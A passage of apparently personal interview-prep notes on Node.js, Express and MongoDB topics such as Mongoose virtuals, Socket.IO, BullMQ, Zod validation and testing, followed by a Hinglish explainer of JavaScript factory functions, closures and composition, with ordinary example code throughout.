⚠️ Use a normal `function`, not an arrow function — `this` must be the document. Also, `pre("save")` does **not** run for `updateOne()` / `findByIdAndUpdate()`; those trigger query middleware instead.

# What are Mongoose virtuals?
Virtuals are computed properties that are not stored in MongoDB.
```js
const userSchema = new mongoose.Schema(
  { firstName: String, lastName: String },
  { toJSON: { virtuals: true } }   // include virtuals in res.json()
);

userSchema.virtual("fullName").get(function () {
  return `${this.firstName} ${this.lastName}`;
});

const user = new User({ firstName: "Priti", lastName: "Bishnoi" });
console.log(user.fullName); // "Priti Bishnoi"  (not saved in the DB)
```

# What does lean() do in Mongoose?
`lean()` returns plain JavaScript objects instead of full Mongoose documents. It's faster and uses less memory, but you lose document methods (`save()`), getters/setters, and virtuals.
```js
const users = await User.find().lean();   // ✅ best for read-only API responses
```

# Embedding vs Referencing in MongoDB?
- **Embedding** — store related data inside the same document. One read gets everything; best for data that's read together and doesn't grow unbounded (e.g. address inside user, items inside an order).
- **Referencing** — store an ObjectId and fetch separately (`populate` / `$lookup`). Best for large or shared data, many-to-many relations, or arrays that can grow without limit (e.g. comments, followers).

```js
// Embedded
{ _id: 1, name: "Priti", address: { city: "Delhi", pin: "110001" } }

// Referenced
{ _id: 10, title: "Post", author: ObjectId("64abc...") }
```
Remember the 16 MB document size limit.

# SQL vs NoSQL?
| | SQL (MySQL, PostgreSQL) | NoSQL (MongoDB) |
|---|---|---|
| Data model | Tables, rows, fixed schema | Documents (JSON-like), flexible schema |
| Relations | JOINs, foreign keys | Embedding or references / $lookup |
| Transactions | Strong ACID by design | Multi-document ACID supported (replica sets) |
| Scaling | Mostly vertical (read replicas for reads) | Built for horizontal scaling (sharding) |
| Best for | Highly relational data, complex queries, finance | Fast-changing schemas, large volume, nested data |

# What are WebSockets / Socket.IO?
HTTP is request → response. **WebSocket** keeps a single persistent, full-duplex connection open so the server can push data to the client at any time — ideal for chat, live notifications and dashboards.
```js
const http = require("http");
const { Server } = require("socket.io");

const server = http.createServer(app);
const io = new Server(server, { cors: { origin: "http://localhost:5173" } });

io.on("connection", (socket) => {
  socket.on("chat:message", (msg) => {
    io.emit("chat:message", msg);   // broadcast to everyone
  });
});

server.listen(3000);
```
With multiple server instances, use the **Redis adapter** so events reach clients connected to other instances.

# What are message queues (BullMQ / RabbitMQ) and why use them?
A message queue lets the API hand off slow work (emails, image processing, reports) to background workers instead of making the user wait.
```js
// producer (API)
const { Queue } = require("bullmq");
const emailQueue = new Queue("emails", { connection: { host: "127.0.0.1", port: 6379 } });

app.post("/signup", async (req, res) => {
  const user = await User.create(req.body);
  await emailQueue.add("welcome", { userId: user._id });   // respond immediately
  res.status(201).json(user);
});

// worker (separate process)
const { Worker } = require("bullmq");
new Worker("emails", async (job) => sendWelcomeEmail(job.data.userId),
  { connection: { host: "127.0.0.1", port: 6379 } });
```
Benefits: faster responses, retries on failure, load smoothing, decoupled services.

# How do you validate request data?
Never trust client input. Validate shape and types at the edge of your API, e.g. with Joi or Zod:
```js
const { z } = require("zod");

const createUserSchema = z.object({
  name: z.string().min(2),
  email: z.string().email(),
  age: z.number().int().min(18).optional()
});

const validate = (schema) => (req, res, next) => {
  const result = schema.safeParse(req.body);
  if (!result.success) return res.status(400).json({ errors: result.error.issues });
  req.body = result.data;
  next();
};

app.post("/users", validate(createUserSchema), createUser);
```

# How do you test a Node.js / Express API?
- **Unit tests** — test functions/services in isolation (Jest / Vitest / node:test), mock the DB.
- **Integration tests** — test routes end-to-end with **Supertest** against an in-memory DB (mongodb-memory-server).
```js
const request = require("supertest");
const app = require("../app"); // export app WITHOUT calling listen()

test("GET /health returns ok", async () => {
  const res = await request(app).get("/health");
  expect(res.status).toBe(200);
  expect(res.body).toEqual({ status: "ok" });
});
```

# How do you log in production?
Use a structured logger such as **pino** or **winston** instead of `console.log`:
- JSON logs with levels (`info`, `warn`, `error`) and timestamps
- Request logging middleware (`pino-http` / `morgan`) with a request ID
- Never log passwords, tokens or full card numbers
- Ship logs to a central system (ELK, Datadog, CloudWatch, Grafana Loki)

# How do you find a memory leak in Node.js?
1. Watch memory over time: `process.memoryUsage().heapUsed` or your monitoring tool — a heap that keeps growing after GC is a leak.
2. Run with `node --inspect server.js`, open `chrome://inspect`, take **heap snapshots** before and after load, and compare which objects keep growing.
3. Common causes: global arrays/maps that only grow, caches without limits/TTL, event listeners never removed (`MaxListenersExceededWarning`), closures holding large objects, unclosed timers/intervals.

# What is API versioning?
Versioning lets you change an API without breaking existing clients.
```js
app.use("/api/v1/users", userRoutesV1);
app.use("/api/v2/users", userRoutesV2);
```
Other styles: header (`Accept: application/vnd.myapp.v2+json`) or query (`?version=2`). URL versioning is the most common and easiest to debug.

# What is a microservices architecture?
Instead of one large application (monolith), the system is split into small, independently deployable services (auth, orders, payments, notifications), each owning its own data. They communicate via HTTP/gRPC or asynchronously via message queues/events, usually behind an API gateway.

- ✅ Independent deployment and scaling, team autonomy, fault isolation
- ❌ More operational complexity (networking, monitoring, distributed transactions, data consistency)

Start with a well-structured monolith; split into services when scaling or team size actually needs it.





```js

Factory function

Factory function kya hai?
Ek line mein: Factory function ek normal function hai jo naya object banakar return karta hai. Isme new ya class ki zarurat nahi hoti.

Naam se samjho: factory (kaarkhana) ek hi design se bahut saare products banata hai. Factory function bhi ek hi function se bahut saare objects banata hai.

function createUser(name, age) {
  return {
    name,
    age,
    greet() {
      return `Hi, I am ${name}`;
    },
  };
}

const u1 = createUser('vipin', 27);
const u2 = createUser('priti', 26);

u1.greet();      // 'Hi, I am vipin'
u2.greet();      // 'Hi, I am piti'
u1 === u2;       // false (har call pe naya object)

Pehchaan: function ka naam aksar create... ya make... se shuru hota hai, aur andar ek object return hota hai.

1. Factory ki zarurat kyun? Bina factory ke problem
// ❌ Har user ke liye copy-paste
const user1 = { name: 'Vinay', age: 25, greet() { return 'Hi, I am Vinay'; } };
const user2 = { name: 'Raj',   age: 30, greet() { return 'Hi, I am Raj'; } };
const user3 = { name: 'Amit',  age: 28, greet() { return 'Hi, I am Amit'; } };
Code repeat ho raha hai (DRY toota)
greet badalna ho to har jagah badalna padega
Typo ka khatra (kisi object mein nmae likh diya)
Factory se: structure ek jagah define hua, aur objects jitne chaho bana lo.

2. Sabse bada fayda: private data (closure se) 🔒
function createBankAccount(owner, initial = 0) {
  let balance = initial;              // 🔒 PRIVATE: bahar se access nahi

  return {
    owner,                            // public
    deposit(amount) {
      if (amount <= 0) throw new Error('Invalid amount');
      balance += amount;
      return balance;
    },
    withdraw(amount) {
      if (amount > balance) throw new Error('Insufficient balance');
      balance -= amount;
      return balance;
    },
    getBalance() {
      return balance;
    },
  };
}

const acc = createBankAccount('Vinay', 1000);
acc.deposit(500);          // 1500
acc.getBalance();          // 1500
acc.balance;               // undefined ❌ (direct access nahi)
acc.balance = 999999;      // naya property bana, asli balance pe koi asar nahi
acc.getBalance();          // 1500 ✅ safe
Kaise kaam karta hai: balance function ka local variable hai. Return hue methods use closure se yaad rakhte hain. Har call pe naya balance banta hai, isliye har account alag hai (jaise Case C mein dekha tha).

acc1 ──► { deposit, withdraw, getBalance } ──closure──► balance #1
acc2 ──► { deposit, withdraw, getBalance } ──closure──► balance #2



3. Factory vs Class vs Constructor function
// 1️⃣ Factory function
function createUser(name) {
  return { name, greet: () => `Hi ${name}` };
}
const a = createUser('Vinay');          // new nahi

// 2️⃣ Constructor function (purana tareeka)
function User(name) {
  this.name = name;
}
User.prototype.greet = function () { return `Hi ${this.name}`; };
const b = new User('Vinay');            // new ZAROORI

// 3️⃣ Class (ES6, constructor ka saaf syntax)
class UserClass {
  #secret = 'hidden';                   // private field (ES2022)
  constructor(name) { this.name = name; }
  greet() { return `Hi ${this.name}`; }
}
const c = new UserClass('Vinay');       // new ZAROORI

this wali problem (interview favorite):

class Counter {
  count = 0;
  inc() { this.count++; }
}
const c = new Counter();
setTimeout(c.inc, 100);   // ❌ TypeError: 'this' undefined (method alag ho gaya)

// Factory mein yeh problem hai hi nahi:
function createCounter() {
  let count = 0;
  return { inc: () => ++count };
}
const f = createCounter();
setTimeout(f.inc, 100);   // ✅ chalega, closure hai, 'this' nahi

Memory wala nuksaan:

const users = Array.from({ length: 100000 }, (_, i) => createUser('U' + i));
// ⚠️ 1 lakh objects, har ek ke paas APNA greet function → 1 lakh functions

const users2 = Array.from({ length: 100000 }, (_, i) => new UserClass('U' + i));
// ✅ greet sirf EK baar prototype pe, sab share karte hain

Kuch objects ho to farak nahi padta. Lakhon objects ho to class better hai.

4. Composition: factory ka superpower 🧩

Class mein inheritance (extends) hota hai: "kya hai (is-a)". Factory mein composition: "kya kar sakta hai (has-a / can-do)".

// Chhote chhote "abilities" banao
const canWalk = (state) => ({ walk: () => `${state.name} walk kar raha hai` });
const canSwim = (state) => ({ swim: () => `${state.name} swim kar raha hai` });
const canFly  = (state) => ({ fly:  () => `${state.name} udd raha hai` });

// Jo chahiye, woh jodo
function createDuck(name) {
  const state = { name };
  return { ...state, ...canWalk(state), ...canSwim(state), ...canFly(state) };
}

function createFish(name) {
  const state = { name };
  return { ...state, ...canSwim(state) };
}

createDuck('Donald').fly();   // 'Donald udd raha hai'
createFish('Nemo').swim();    // 'Nemo swim kar raha hai'
createFish('Nemo').fly;       // undefined (fish nahi udti ✅)

Inheritance mein aksar ulta-seedha tree ban jaata hai ("Duck Bird hai, lekin swim bhi karta hai; Fish ko swim kahan se doon?"). Composition mein jo chahiye, jodo. Isi ko kehte hain: "Composition over inheritance."


React developer ke liye: custom hook bhi factory jaisa hi hai, kyunki har component ko apna alag state milta hai:

function useCounter() {
  const [count, setCount] = useState(0);
  return { count, inc: () => setCount(c => c + 1) };
}
Real Node example: API client factory

// apiClient.js
const axios = require('axios');

module.exports = function createApiClient({ baseURL, token }) {
  const client = axios.create({ baseURL, timeout: 5000 });

  client.interceptors.request.use((config) => {
    config.headers.Authorization = `Bearer ${token}`;   // 🔒 token private
    return config;
  });

  return {
    getUser: (id) => client.get(`/users/${id}`).then(r => r.data),
    createOrder: (data) => client.post('/orders', data).then(r => r.data),
  };
};
const createApiClient = require('./apiClient');

const paymentApi = createApiClient({ baseURL: 'https://pay.example.com', token: process.env.PAY_TOKEN });
const crmApi     = createApiClient({ baseURL: 'https://crm.example.com', token: process.env.CRM_TOKEN });
// ✅ Ek code, do alag clients, alag settings, token bahar leak nahi hota





"A factory function is a regular function that creates and returns a new object, without using new or classes. It gives us reusable object creation in one place, and because each call creates a new closure, it gives truly private state: variables inside the factory can only be reached through the returned methods. It also avoids this binding bugs, since methods use the closure instead of this, and it supports composition, building objects by combining small behaviours instead of deep inheritance. The trade-off is memory: every object gets its own copies of the methods, while a class shares them on the prototype, and instanceof doesn't work. Node and its ecosystem use factories everywhere: express(), http.createServer(), crypto.createHash(), axios.create() and middleware like cors()."
```